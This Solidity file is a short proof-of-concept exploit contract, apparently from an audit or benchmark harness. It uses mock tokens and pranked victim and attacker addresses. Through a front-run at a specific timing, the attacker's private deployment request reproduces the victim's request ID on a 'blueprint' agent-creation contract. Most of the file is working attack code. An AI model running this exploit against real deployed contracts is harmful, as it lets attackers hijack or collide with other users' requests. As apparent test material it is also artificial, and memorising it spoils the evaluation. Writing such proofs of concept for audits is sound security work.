// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC20.sol";

contract Exploit_9013_L08_r1 is ExhibitHarness {
    address private victim;
    address private attacker;
    address private attackerWorker;

    bytes32 private constant PROJECT_ID_VICTIM = bytes32(uint256(1));
    bytes32 private constant PROJECT_ID_ATTACKER = bytes32(uint256(2));
    string private constant BASE64 = "base64Proposal";
    string private constant SERVER_URL = "serverURL";

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_specific_timing", 1);

        victim = address(0xBEEF);
        attacker = address(0xCAFE);
        attackerWorker = address(0xDEAD);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));

        _setupProtocol();

        vm.warp(1000);

        vm.prank(victim);
        bytes32 victimRequestID = blueprint.createAgentWithToken(
            PROJECT_ID_VICTIM, BASE64, address(0), SERVER_URL, address(mockToken)
        );

        vm.prank(attacker);
        bytes32 attackerRequestID = blueprint.createProjectIDAndPrivateDeploymentRequest(
            PROJECT_ID_ATTACKER, BASE64, attackerWorker, SERVER_URL
        );

        assertEq(attackerRequestID, victimRequestID, "requestID collision should not happen");
    }

    function _setupProtocol() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), 100e18);
        blueprint.setUpdateCreateAgentTokenCost(address(mockToken), 100e18);

        mockToken.mint(victim, 1000e18);
        mockToken.mint(attacker, 1000e18);

        vm.prank(victim);
        mockToken.approve(address(blueprint), type(uint256).max);
        vm.prank(attacker);
        mockToken.approve(address(blueprint), type(uint256).max);
    }
}
